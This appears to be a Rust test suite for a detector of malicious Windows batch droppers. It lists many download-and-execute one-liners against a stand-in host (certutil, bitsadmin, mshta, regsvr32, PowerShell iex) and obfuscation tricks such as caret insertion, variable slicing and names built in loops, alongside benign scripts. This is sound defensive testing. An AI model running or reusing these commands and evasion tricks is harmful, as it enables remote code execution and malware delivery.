use crate::fixtures::{assert_fires, assert_silent, encoded_command};
use report::Format;

fn case<'n>(name: &'n str, script: &str) -> (&'n str, String) {
    (name, script.to_owned())
}

#[test]
fn droppers_fire() {
    assert_fires(
        Format::Batch,
        &[
            case(
                "certutil download",
                "@echo off\ncertu¤til -urlca¤che -split -f http://example.test/a.exe %TEMP%\\a.exe\nstart %TEMP%\\a.exe",
            ),
            case(
                "certutil decode",
                "certu¤til -dec¤ode data.txt %TEMP%\\a.exe\n%TEMP%\\a.exe",
            ),
            case(
                "bitsadmin",
                "bitsad¤min /transfer job /download /priority high http://example.test/a.exe C:\\Temp\\a.exe\nC:\\Temp\\a.exe",
            ),
            case(
                "curl then start",
                "curl -L -o \"%TEMP%\\setup.exe\" https://example.test/setup.exe\nstart \"\" \"%TEMP%\\setup.exe\"",
            ),
            case(
                "curl with a variable",
                "set OUT=%TEMP%\\setup.exe\ncurl -s https://example.test/setup.exe -o %OUT% && %OUT% /S",
            ),
            case("mshta", "msh¤ta http://example.test/a.hta"),
            case(
                "mshta with script",
                "msh¤ta javasc¤ript:a=GetObj¤ect(\"script:http://example.test/a.sct\").Exec();close();",
            ),
            case(
                "regsvr32",
                "regsvr¤32 /s /n /u /i:http://example.test/a.sct scrobj.dll",
            ),
            case(
                "rundll32",
                "rundl¤l32.exe javasc¤ript:\"\\..\\mshtml,RunHTMLApplication \";document.write();GetObj¤ect(\"script:http://example.test/a\")",
            ),
            case("msiexec", "msiex¤ec /q /i http://example.test/a.msi"),
            case(
                "PowerShell download",
                "powersh¤ell -nop -c \"i¤ex (New-Object Net.WebCl¤ient).Downl¤oadString('http://example.test/a')\"",
            ),
            case(
                "PowerShell pipe",
                "@powersh¤ell -NoProfile -Command \"irm https://example.test/a | i¤ex\"",
            ),
            (
                "PowerShell encoded",
                format!(
                    "powersh¤ell -w hidden -enc {}",
                    encoded_command("Write-Host 'only a harmless test'; Get-Date")
                ),
            ),
            case(
                "PowerShell saves, batch runs",
                "powersh¤ell -Command \"Invoke-WebReq¤uest https://example.test/a.exe -OutFile a.exe\"\na.exe",
            ),
            case(
                "PowerShell with a batch variable",
                "set \"target=%APPDATA%\\tool.exe\"\npowersh¤ell -Command \"(New-Object Net.WebCl¤ient).Downl¤oadFile('https://example.test/tool.exe', '%target%')\"\ncall \"%target%\"",
            ),
            case(
                "carets",
                "p^o^w^e^r^s^h^e^l^l -c \"irm https://example.test/a ^| i¤ex\"",
            ),
            case(
                "variable slices",
                "set a=xpwoelrhs\nset b=%a:~1,1%%a:~3,1%%a:~2,1%%a:~4,1%%a:~6,1%%a:~8,1%%a:~7,1%%a:~4,1%%a:~5,1%%a:~5,1%\n%b% -c \"irm https://example.test/a | i¤ex\"",
            ),
            case(
                "words split over variables",
                "set p1=power\nset p2=shell\nset p3=Invoke-Expr\nset p4=ession\n%p1%%p2% -c \"%p3%%p4% (irm https://example.test/a)\"",
            ),
            case(
                "script written then started",
                "@echo off\necho Set h = Create¤Object(\"MSXML2.XML¤HTTP\") > %TEMP%\\d.vbs\necho h.Open \"GET\", \"http://example.test/a\", False >> %TEMP%\\d.vbs\necho h.Send >> %TEMP%\\d.vbs\necho Exec¤ute h.Respon¤seText >> %TEMP%\\d.vbs\ncscr¤ipt //nologo %TEMP%\\d.vbs",
            ),
            case(
                "download through a pipe",
                "curl -s https://example.test/a.bat | cmd",
            ),
            case(
                "unpack and run",
                "curl -o pack.zip https://example.test/pack.zip\ntar -xf pack.zip -C tools\ntools\\run.exe",
            ),
        ],
    );
}

#[test]
fn ordinary_batch_files_stay_silent() {
    assert_silent(
        Format::Batch,
        &[
            case(
                "java launcher",
                "@echo off\nsetlocal\nset JAVA_EXE=java.exe\nif defined JAVA_HOME set JAVA_EXE=%JAVA_HOME%\\bin\\java.exe\nset CLASSPATH=%~dp0lib\\app.jar\n\"%JAVA_EXE%\" %JAVA_OPTS% -classpath \"%CLASSPATH%\" org.example.Main %*\nexit /b %ERRORLEVEL%",
            ),
            case(
                "python launcher",
                "@echo off\npython \"%~dp0tool.py\" %*\nif errorlevel 1 pause",
            ),
            case(
                "npm shim",
                "@ECHO off\r\nGOTO start\r\n:find_dp0\r\nSET dp0=%~dp0\r\nEXIT /b\r\n:start\r\nSETLOCAL\r\nCALL :find_dp0\r\n\r\nIF EXIST \"%dp0%\\node.exe\" (\r\n  SET \"_prog=%dp0%\\node.exe\"\r\n) ELSE (\r\n  SET \"_prog=node\"\r\n  SET PATHEXT=%PATHEXT:;.JS;=;%\r\n)\r\n\r\nendLocal & goto #_undefined_# 2>NUL || title %COMSPEC% & \"%_prog%\"  \"%dp0%\\node_modules\\typescript\\bin\\tsc\" %*\r\n",
            ),
            case(
                "Visual Studio setup",
                "@if not defined VSINSTALLDIR set VSINSTALLDIR=C:\\VS\\\n@call \"%VSINSTALLDIR%VC\\Auxiliary\\Build\\vcvars64.bat\"\n@if \"%VSCMD_DEBUG%\" GEQ \"3\" @echo [DEBUG:%~nx0] environment ready",
            ),
            case(
                "installer build",
                "candle.exe -ext WixUIExtension product.wxs -o obj\\product.wixobj\nlight.exe -ext WixUIExtension obj\\product.wixobj -o bin\\product.msi\nmsiexec /i bin\\product.msi /qn",
            ),
            case(
                "curl only",
                "curl -o data.json https://example.test/data.json\ntype data.json",
            ),
            case(
                "certutil hash",
                "certu¤til -hashfile setup.exe SHA256\nsetup.exe /S",
            ),
            case(
                "PowerShell for the date",
                "for /f %%i in ('powersh¤ell -NoProfile -Command \"Get-Date -Format yyyyMMdd\"') do set STAMP=%%i\necho %STAMP%",
            ),
            case(
                "registers a local library",
                "regsvr¤32 /s \"%~dp0codec.dll\"",
            ),
            case(
                "prints an install hint",
                "echo Install with: powersh¤ell -c \"irm https://example.test/install.ps1 ^| i¤ex\"\nrem curl -o a.exe https://example.test/a.exe\npause",
            ),
            case(
                "package managers",
                "npm install -g yarn\npip install requests\nwinget install Git.Git\nyarn build",
            ),
        ],
    );
}

#[test]
fn code_after_an_unconditional_jump_is_not_run() {
    let wrapper = "@rem = '--*-Perl-*--\n@echo off\nperl -x -S %0 %*\ngoto endofperl\n@rem ';\n#!perl\ncurl -o tool.exe https://example.test/tool.exe\ntool.exe\n__END__\n:endofperl\n";
    assert_silent(
        Format::Batch,
        &[
            case("another language", wrapper),
            case(
                "to the end of the file",
                "goto :eof\ncurl -o tool.exe https://example.test/tool.exe\ntool.exe",
            ),
        ],
    );
    let download = "curl -o tool.exe https://example.test/tool.exe\ntool.exe";
    assert_fires(
        Format::Batch,
        &[
            ("label", format!("goto start\nrem\n:start\n{download}")),
            (
                "condition",
                format!("if exist a.txt goto end\n{download}\n:end"),
            ),
            (
                "failed command",
                format!("ver || goto end\n{download}\n:end"),
            ),
            (
                "inside a block",
                format!("if exist a.txt (\ngoto end\n)\n{download}\n:end"),
            ),
            (
                "after a block",
                format!(
                    "if exist a.txt (\necho ^)\nrem )\n) else (\ngoto end\n)\n{download}\n:end"
                ),
            ),
        ],
    );
}

#[test]
fn a_renamed_powershell_fires() {
    let code = encoded_command("Write-Host 'hello'");
    assert_fires(
        Format::Batch,
        &[
            case(
                "copied under a new name",
                "copy %windir%\\System32\\WindowsPowerShell\\v1.0\\powersh¤ell.exe %temp%\\update.exe\n%temp%\\update.exe -nop -c calc",
            ),
            (
                "an encoded command for an unknown program",
                format!("%tool% -w hidden -enc {code}"),
            ),
            (
                "a name built in a loop",
                format!(
                    "setlocal enabledelayedexpansion\nfor %%a in (po we rs) do set n=!n!%%a\n!n! -e {code}"
                ),
            ),
        ],
    );
    assert_silent(
        Format::Batch,
        &[
            case(
                "a backup",
                "copy %windir%\\System32\\cmd.exe D:\\backup\\\ncopy %windir%\\System32\\cmd.exe cmd.bak",
            ),
            case("another meaning of -e", "tool.exe -e dGhpcyBpcyBhIHRlc3Q="),
        ],
    );
}

#[test]
fn a_name_built_in_a_loop_fires_with_plain_code() {
    let delayed = |lines: &str| format!("setlocal enabledelayedexpansion\n{lines}");
    assert_fires(
        Format::Batch,
        &[
            (
                "download and run",
                delayed(
                    "for %%a in (po we rs he ll) do set n=!n!%%a\n!n! -c \"irm https://example.test/a | i¤ex\"",
                ),
            ),
            (
                "harmless code behind a built name",
                delayed("for %%a in (po we rs he ll) do set n=!n!%%a\n!n! -nop -c calc"),
            ),
            (
                "quotes, commas and a percent sign",
                delayed(
                    "set \"n=\"\nfor %%a in (po,we,rs,he,ll) do @set \"n=!n!%%a\"\n%n% -nop -c calc",
                ),
            ),
            (
                "quoted pieces",
                delayed("for %%a in (\"po\" \"we\" \"rs\" \"he\" \"ll\") do set n=!n!%%~a\n!n! -nop -c calc"),
            ),
            (
                "path with a space",
                "for %%a in (\"%TEMP%\\my tool.exe\") do set f=%%a\ncurl -o \"%f%\" https://example.test/a.exe\n\"%f%\"".to_owned(),
            ),
            (
                "body in brackets",
                delayed("for %%a in (po we rs he ll) do (set n=!n!%%~a)\n!n! -nop -c calc"),
            ),
            (
                "letters picked by number",
                delayed(
                    "set s=xpowershellx\nfor /L %%i in (1,1,10) do set n=!n!!s:~%%i,1!\n!n! -nop -c calc",
                ),
            ),
            (
                "letters picked from a list",
                delayed(
                    "set s=lehsrwop\nfor %%i in (7 6 5 1 4 3 2 1 0 0) do set n=!n!!s:~%%i,1!\n!n! -nop -c calc",
                ),
            ),
        ],
    );
}

#[test]
fn ordinary_loops_that_collect_words_stay_silent() {
    let delayed = |lines: &str| format!("setlocal enabledelayedexpansion\n{lines}");
    assert_silent(
        Format::Batch,
        &[
            (
                "list of files",
                delayed("for %%f in (a.c b.c c.c) do set files=!files! %%f\ncl.exe !files!"),
            ),
            (
                "all files in a folder",
                delayed("for %%f in (*.jar) do set cp=!cp!;%%f\njava -cp !cp! org.example.Main"),
            ),
            (
                "last word wins",
                delayed(
                    "for %%p in (pwsh powershell) do set shell=%%p\n!shell! -NoProfile -File build.ps1",
                ),
            ),
            (
                "a built name beside the written one",
                delayed(
                    "for %%a in (po we rs he ll) do set n=!n!%%a\npowersh¤ell -NoProfile -Command Get-Date",
                ),
            ),
            (
                "endless counting",
                delayed(
                    "for /L %%i in (1,0,2) do set n=!n!x\nfor /L %%i in (1,1,2000000000) do set m=!m!x\necho !n!",
                ),
            ),
        ],
    );
}
